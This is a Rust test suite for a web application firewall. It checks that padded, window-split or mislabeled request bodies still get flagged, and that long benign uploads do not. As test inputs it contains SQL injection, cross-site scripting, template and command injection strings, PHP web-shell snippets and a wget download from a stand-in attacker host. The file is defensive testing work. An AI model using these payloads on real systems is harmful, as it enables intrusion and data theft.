//! Payloads hidden past what is inspected: padding, window boundaries, the content
//! and not the header deciding what is a file, limits on the raw bytes; and long
//! benign input that stays clean.

use pattern_guard_waf::Inspector;

use crate::harness::*;

/// Padding a value past 8 KiB, or a body past the inspected size, used to hide a payload
/// behind it: the rest was never inspected and reached the application.
#[test]
fn padding_cannot_push_a_payload_past_inspection() {
    let w = Inspector::new();
    let form = "application/x-www-form-urlencoded";
    let json = "application/json";
    // one long value: payload after 9 000 bytes, across a window boundary, deep inside
    for pad in [9000, 8150, 8190, 30_000, 60_000] {
        let f = format!("q={}{}", "a".repeat(pad), SQLI.replace(' ', "+"));
        assert!(
            request_score(&w, &[], Some(form), f.as_bytes()) >= BLOCK,
            "form {pad}"
        );
        let j = format!("{{\"q\":\"{}{SQLI}\"}}", "a".repeat(pad));
        assert!(
            request_score(&w, &[], Some(json), j.as_bytes()) >= BLOCK,
            "json {pad}"
        );
    }
    let xss = format!(
        "{{\"bio\":\"{}<script>alert(document.cookie)</script>\"}}",
        prose(30_000)
    );
    assert!(
        request_score(&w, &[], Some(json), xss.as_bytes()) >= BLOCK,
        "xss in prose"
    );
    let cookie = format!("sid={}{}", "a".repeat(9000), SQLI);
    assert!(
        request_score(&w, &[("cookie", &cookie)], None, b"") >= BLOCK,
        "cookie"
    );
    // a value longer than the inspected length: the rest can't be seen, so it's flagged
    let huge = format!("{}{SQLI}", "a".repeat(70_000));
    assert!(value_score(&w, &huge) >= BLOCK, "value past max_value_len");
    // a body longer than the inspected size: flagged
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    assert!(
        request_score(&w, &[], Some(json), big.as_bytes()) >= BLOCK,
        "json body"
    );
    let big = format!("pad={}&q={}", "b".repeat(70_000), SQLI.replace(' ', "+"));
    assert!(
        request_score(&w, &[], Some(form), big.as_bytes()) >= BLOCK,
        "form body"
    );
    // multipart: a field after a large file is inspected; past 256 parts is flagged
    let file = noise(200_000, 1);
    let (ct, body) = multipart(&[
        ("photo", Some("a.jpg"), &file),
        ("q", None, SQLI.as_bytes()),
    ]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "field after a file"
    );
    let mut many: Vec<(&str, Option<&str>, &[u8])> = vec![("f", None, b"x"); 300];
    many.push(("q", None, SQLI.as_bytes()));
    let (ct, body) = multipart(&many);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "past 256 parts"
    );
    // a body of parameters is flagged whatever its declared flavour; a raw binary file
    // is checked whole for server code
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    for ct in [Some("application/vnd.api+json"), Some("text/plain"), None] {
        assert!(
            request_score(&w, &[], ct, big.as_bytes()) >= BLOCK,
            "{ct:?}"
        );
    }
    let mut raw = noise(150_000, 3);
    raw.extend_from_slice(b"<?php eval($_POST['x']);");
    assert!(
        request_score(&w, &[], Some("image/png"), &raw) >= BLOCK,
        "raw polyglot"
    );
    // server code in an image, far into the file
    let mut polyglot = noise(150_000, 2);
    polyglot.extend_from_slice(b"<?PHP system($_GET['c']); ?>");
    let (ct, body) = multipart(&[("photo", Some("a.jpg"), &polyglot)]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) >= BLOCK,
        "php deep in an image"
    );
}

/// Long legitimate input stays clean: articles, base64 images, large uploads.
#[test]
fn long_benign_values_and_uploads_stay_clean() {
    let w = Inspector::new();
    let json = "application/json";
    for n in [9000, 20_000, 60_000] {
        let article = format!("{{\"title\":\"Notes\",\"body\":{:?}}}", prose(n));
        assert!(
            request_score(&w, &[], Some(json), article.as_bytes()) < BLOCK,
            "prose {n}"
        );
        let form = format!("comment={}", prose(n).replace(' ', "+"));
        let ct = Some("application/x-www-form-urlencoded");
        assert!(
            request_score(&w, &[], ct, form.as_bytes()) < BLOCK,
            "form prose {n}"
        );
    }
    for seed in 1..6 {
        let image = format!(
            "{{\"avatar\":\"data:image/png;base64,{}\"}}",
            base64(&noise(40_000, seed))
        );
        assert!(
            request_score(&w, &[], Some(json), image.as_bytes()) < BLOCK,
            "image {seed}"
        );
        let file = noise(500_000, seed);
        let (ct, body) = multipart(&[
            ("title", None, b"Holiday in O'Brien's cottage"),
            ("photo", Some("IMG_0042.jpg"), &file),
            ("caption", None, prose(2000).as_bytes()),
        ]);
        assert!(
            request_score(&w, &[], Some(&ct), &body) < BLOCK,
            "upload {seed}"
        );
    }
    // raw file uploads (`PUT /files/x`) larger than the inspected size
    let png = noise(300_000, 9);
    assert!(
        request_score(&w, &[], Some("image/png"), &png) < BLOCK,
        "raw image"
    );
    let octets = Some("application/octet-stream");
    assert!(request_score(&w, &[], octets, &png) < BLOCK, "raw octets");
    let csv = (0..20_000)
        .map(|i| format!("{i},O'Brien,42.50\n"))
        .collect::<Vec<_>>()
        .concat();
    assert!(
        request_score(&w, &[], Some("text/csv"), csv.as_bytes()) < BLOCK,
        "csv"
    );
    let text_file = prose(200_000);
    let (ct, body) = multipart(&[("doc", Some("notes.txt"), text_file.as_bytes())]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) < BLOCK,
        "large text file"
    );
}

/// `flag_oversize = false` keeps the old behaviour: the inspected prefix only.
#[test]
fn oversize_flag_can_be_turned_off() {
    let mut w = Inspector::new();
    w.flag_oversize = false;
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    assert!(request_score(&w, &[], Some("application/json"), big.as_bytes()) < BLOCK);
    w.max_body_len = 1 << 20;
    assert!(request_score(&w, &[], Some("application/json"), big.as_bytes()) >= BLOCK);
}

/// Long values are inspected in windows that share at least 1 KiB. The next window used to
/// start after the first whitespace in the last 1 KiB, so a payload whose own space sat on
/// the last byte of a window was in neither window whole (`admin' --` scored 0).
#[test]
fn window_boundaries_cannot_split_a_payload() {
    let w = Inspector::new();
    let json = Some("application/json");
    for payload in [
        "admin' --",
        "') OR ('a'='a",
        "\" OR \"\"=\"",
        "{{ config.items() }}",
        "{{ 7*7 }}",
        "| id",
        "&& whoami",
        "1; DROP TABLE users--",
        "; wget http://evil.example/x -O /tmp/x",
        "<svg onload=alert(document.domain)>",
    ] {
        let k = payload.find(' ').unwrap();
        // the payload's first space at each byte near the end of the first window
        for at in [8191, 8190, 8192 - 1024, 8192 - 1024 - 256, 8000] {
            let v = format!("{}{payload}", "a".repeat(at - k));
            let body = format!("{{\"q\":{v:?}}}");
            assert!(
                request_score(&w, &[], json, body.as_bytes()) >= BLOCK,
                "{payload} at {at}"
            );
        }
    }
    // a form value split at a raw TAB (PHP and most form parsers accept one)
    let p = "admin%27\t--";
    let f = format!("q={}{p}", "a".repeat(8191 - p.find('\t').unwrap()));
    let ct = Some("application/x-www-form-urlencoded");
    assert!(request_score(&w, &[], ct, f.as_bytes()) >= BLOCK, "form");
    // prose around the boundary stays clean
    for at in [8000, 8150, 8191] {
        let v = format!("{}{}", "word ".repeat(at / 5), prose(4000));
        let body = format!("{{\"bio\":{v:?}}}");
        assert!(
            request_score(&w, &[], json, body.as_bytes()) < BLOCK,
            "prose at {at}"
        );
    }
}

/// The client picks the Content-Type, and Go, PHP and Flask apps parse a JSON body whatever
/// it says: a body that reads as JSON or a form is flagged past the inspected size under
/// any type. A file-type header used to switch the flag off (`image/png` with a padded
/// JSON body scored 0). Real files of any type, or none, are not flagged.
#[test]
fn the_content_not_the_header_decides_what_is_a_file() {
    let w = Inspector::new();
    let big = format!("{{\"pad\":\"{}\",\"q\":\"{SQLI}\"}}", "b".repeat(70_000));
    let form = format!("pad={}&q={}", "b".repeat(70_000), SQLI.replace(' ', "+"));
    for ct in [
        "application/octet-stream",
        "image/png",
        "text/csv",
        "application/vnd.ms-excel",
        "application/pdf",
        "text/plain",
    ] {
        assert!(
            request_score(&w, &[], Some(ct), big.as_bytes()) >= BLOCK,
            "JSON as {ct}"
        );
        assert!(
            request_score(&w, &[], Some(ct), form.as_bytes()) >= BLOCK,
            "form as {ct}"
        );
    }
    // A form body is a form whatever it holds: frameworks parse `&q=` out of binary or
    // CSV-looking padding too.
    let ct = Some("application/x-www-form-urlencoded");
    let mut bin = noise(70_000, 4);
    bin.retain(|&c| c != b'&');
    bin.extend_from_slice(b"&q=%27+UNION+SELECT+username,password+FROM+users--");
    assert!(request_score(&w, &[], ct, &bin) >= BLOCK, "binary form");
    // a small form-shaped body under another type is inspected as a form
    let small = format!("a=1&q={}", SQLI.replace(' ', "+"));
    assert!(request_score(&w, &[], Some("application/octet-stream"), small.as_bytes()) >= BLOCK);
    // files: binary content, plain text and CSV, whatever the type (`curl -T` sends none)
    let image = noise(300_000, 8);
    let text = prose(300_000);
    let csv = (0..20_000)
        .map(|i| format!("{i},O'Brien,42.50\n"))
        .collect::<Vec<_>>()
        .concat();
    for ct in [
        None,
        Some("application/octet-stream"),
        Some("image/jpeg"),
        Some("text/plain"),
    ] {
        assert!(
            request_score(&w, &[], ct, &image) < BLOCK,
            "image as {ct:?}"
        );
        assert!(
            request_score(&w, &[], ct, text.as_bytes()) < BLOCK,
            "text as {ct:?}"
        );
        assert!(
            request_score(&w, &[], ct, csv.as_bytes()) < BLOCK,
            "csv as {ct:?}"
        );
    }
    // server code far into a file is still found
    let mut shell = noise(300_000, 9);
    shell.extend_from_slice(b"<?php system($_GET['c']); ?>");
    assert!(
        request_score(&w, &[], None, &shell) >= BLOCK,
        "polyglot, no type"
    );
}

/// Limits apply to the bytes received. Invalid UTF-8 is read as U+FFFD (3 bytes) and UTF-16
/// CJK text grows by half, so a Latin-1 body under the body limit used to be flagged as a
/// value over the value limit.
#[test]
fn limits_apply_to_raw_bytes() {
    let w = Inspector::new();
    let latin1 = |n: usize| -> Vec<u8> {
        prose(n)
            .bytes()
            .take(n)
            .enumerate()
            .map(|(i, c)| {
                if i % 8 == 0 && c.is_ascii_lowercase() {
                    0xE9
                } else {
                    c
                }
            })
            .collect()
    };
    let text = latin1(60_000);
    let ct = Some("text/plain; charset=iso-8859-1");
    assert!(request_score(&w, &[], ct, &text) < BLOCK, "Latin-1 text");
    let mut xml = b"<note><p>".to_vec();
    xml.extend_from_slice(&latin1(58_000));
    xml.extend_from_slice(b"</p></note>");
    let ct = Some("application/xml; charset=windows-1252");
    assert!(request_score(&w, &[], ct, &xml) < BLOCK, "windows-1252 XML");
    let mut form = b"comment=".to_vec();
    form.extend(
        latin1(60_000)
            .iter()
            .map(|&c| if c == b' ' { b'+' } else { c }),
    );
    let ct = Some("application/x-www-form-urlencoded; charset=iso-8859-1");
    assert!(request_score(&w, &[], ct, &form) < BLOCK, "Latin-1 form");
    let field = latin1(60_000);
    let (ct, body) = multipart_raw(&[("Content-Disposition: form-data; name=\"bio\"", &field)]);
    assert!(
        request_score(&w, &[], Some(&ct), &body) < BLOCK,
        "Latin-1 field"
    );
    let cjk = format!("<n>{}</n>", "日本語のテキストです。".repeat(1900));
    let utf16: Vec<u8> = [0xFF, 0xFE]
        .into_iter()
        .chain(cjk.encode_utf16().flat_map(u16::to_le_bytes))
        .collect();
    assert!(
        request_score(&w, &[], Some("application/xml"), &utf16) < BLOCK,
        "UTF-16"
    );
    // the text is inspected whole: a payload at its end is found
    let mut attack = latin1(60_000);
    attack.extend_from_slice(SQLI.as_bytes());
    let ct = Some("text/plain; charset=iso-8859-1");
    assert!(
        request_score(&w, &[], ct, &attack) >= BLOCK,
        "payload after Latin-1"
    );
}
